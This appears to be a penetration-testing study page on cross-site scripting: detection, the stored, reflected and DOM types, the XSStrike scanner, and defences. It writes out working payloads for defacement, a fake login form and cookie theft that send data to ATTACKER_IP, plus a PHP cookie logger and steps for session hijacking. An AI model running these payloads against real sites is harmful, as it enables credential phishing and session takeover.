---
tool: Cross-Site Scripting (XSS)
slug: xss
kind: technique
stages: [pre-compromise]
group: web
order: 80
targets: [windows, linux]
category: Running your JavaScript in a victim's browser
platforms: [web]
services: [http, https]
ports: [80, 443, 8080, 8443]
tags: [web, xss, stored, reflected, dom, phishing, session-hijacking, blind-xss]
attack: [T1059.007, T1189, T1539]
summary: Poor input sanitisation lets you write JavaScript into a page that other users then execute. It runs client-side only, in the victim's browser and same-origin, but that is enough to deface a page, phish credentials through a fake login, or steal a session cookie. Confirm the injection, identify the type, then turn it into impact.
references:
  - OWASP: Cross Site Scripting | https://owasp.org/www-community/attacks/xss/
  - PayloadsAllTheThings: XSS | https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection
---

## When to reach for it

Any input that is later rendered in a page — a comment, a search box, an error message, a profile field, even a reflected header like `User-Agent` or `Cookie`. If it comes back into the HTML unescaped, you can inject script. Impact is client-side (no direct server compromise) but high-probability and widely present, so it is always worth testing.

## Confirm it

Inject a payload that is unmistakable when it fires. `window.origin` is better than `alert(1)` because it reveals which origin ran the code (useful when the form sits in a cross-domain iframe):

```html
<script>alert(window.origin)</script>
<script>print()</script>
<plaintext>
```

If `alert()` is blocked, `print()` pops the print dialog and `<plaintext>` stops the page rendering past it — both are easy to spot. View source (Ctrl+U) to see exactly how your input was placed in the HTML.

## The three types

- **Stored (persistent)** — your payload is saved server-side and runs for *every* viewer (posts, comments, usernames). The most critical type; aim it at where staff will open it. Confirm by reloading — it fires again.
- **Reflected (non-persistent)** — your input is echoed straight back in the response (a search result, an error) but not stored. It only affects whoever opens *your* crafted request. If it is a `GET`, deliver it as a URL: `?task=<script>alert(window.origin)</script>`.
- **DOM-based** — never reaches the server; client-side JavaScript reads a **source** (e.g. `document.URL`, a `#fragment`) and writes it to a **sink** (`innerHTML`, `document.write()`, jQuery `.html()/.append()`). `innerHTML` refuses `<script>` tags, so use a tag that fires an event handler instead:

```html
<img src="" onerror=alert(window.origin)>
```

## Discovery

- **Manual** — work through payload lists ([PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection), payload-box) and watch for execution; most fail because they target a different injection context (after a quote, inside an attribute, past a filter), so match the payload to how your input is placed.
- **Automated** — scanners (Burp Pro, ZAP) and open-source tools like XSStrike, XSSer and BruteXSS fuzz inputs and compare the rendered source. Always verify a hit by hand.

```bash
git clone https://github.com/s0md3v/XSStrike.git && cd XSStrike && pip install -r requirements.txt
python xsstrike.py -u "http://TARGET/index.php?task=test"
```

- **Code review** — the most reliable method: trace the source→sink path front and back end and craft a payload for that exact context.

## Attacks

**Defacement** (stored XSS) — rewrite the look of the page for every visitor:

```html
<script>document.body.style.background="#141d2b"</script>
<script>document.title="Owned"</script>
<script>document.getElementsByTagName('body')[0].innerHTML="<h1>Owned</h1>"</script>
```

**Phishing** — inject a fake login form that posts to your listener, strip the real input so the page looks like it needs a login, and comment out the leftover markup:

```html
<script>document.write('<h3>Please login to continue</h3><form action=http://ATTACKER_IP><input name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" value="Login"></form>');document.getElementById('urlform').remove();</script><!--
```

Catch the credentials with a small PHP page that logs `username`/`password` then redirects back to the real site (so the victim sees a normal login), rather than a bare `nc -lvnp 80`, which leaves them on an error page.

**Session hijacking / blind XSS** — exfiltrate the cookie to your server. When the vulnerable page is one you cannot see (a support ticket, an admin-only field = *blind* XSS), load a remote script named after the field so the callback tells you which input fired:

```html
<script src=http://ATTACKER_IP/script.js></script>
<img src=x onerror="new Image().src='http://ATTACKER_IP/index.php?c='+document.cookie">
```

Two files on your box do the catching. `script.js` reads the cookie and sends it as a query string — `new Image()` fires the request silently, no redirect or visible fetch:

```javascript
new Image().src='http://ATTACKER_IP/index.php?c='+document.cookie;
```

`index.php` splits the `;`-separated pairs, URL-decodes each and logs it with the victim's IP:

```php
<?php
if (isset($_GET['c'])) {
    $list = explode(";", $_GET['c']);
    foreach ($list as $value) {
        $cookie = urldecode($value);
        $file = fopen("cookies.txt", "a+");
        fputs($file, "Victim IP: {$_SERVER['REMOTE_ADDR']} | Cookie: {$cookie}\n");
        fclose($file);
    }
}
?>
```

Serve both with `php -S 0.0.0.0:80` (or `python3 -m http.server` for a plain file-request log), inject the `<script src>` so the victim's browser loads `script.js`, then watch `cookies.txt` fill. Set the stolen value in the browser's storage (Shift+F9 in Firefox) and reload to ride the victim's session.

## Notes

Keep confirmations benign — an `alert(window.origin)`, a callback to a listener you own — until impact is agreed, and record the parameter, type and payload for the report. `HttpOnly` cookies cannot be read by JavaScript, so cookie theft fails against them; fall back to acting through the session in-browser (CSRF-style API calls). Point every callback only at infrastructure you control. Defence lives at the **source and sink**: validate and sanitise input on *both* ends (DOMPurify), HTML-encode on output (`htmlentities`/`htmlspecialchars`), avoid raw sinks (`innerHTML`, `document.write`), and layer a strict `Content-Security-Policy` (`script-src 'self'`) with `HttpOnly`/`Secure` cookies. In scope and authorised only; anything captured is sensitive loot. See also [SSRF and XXE](/cpts/#tool-ssrf-xxe) and [web attacks](/cpts/#tool-web-attacks).
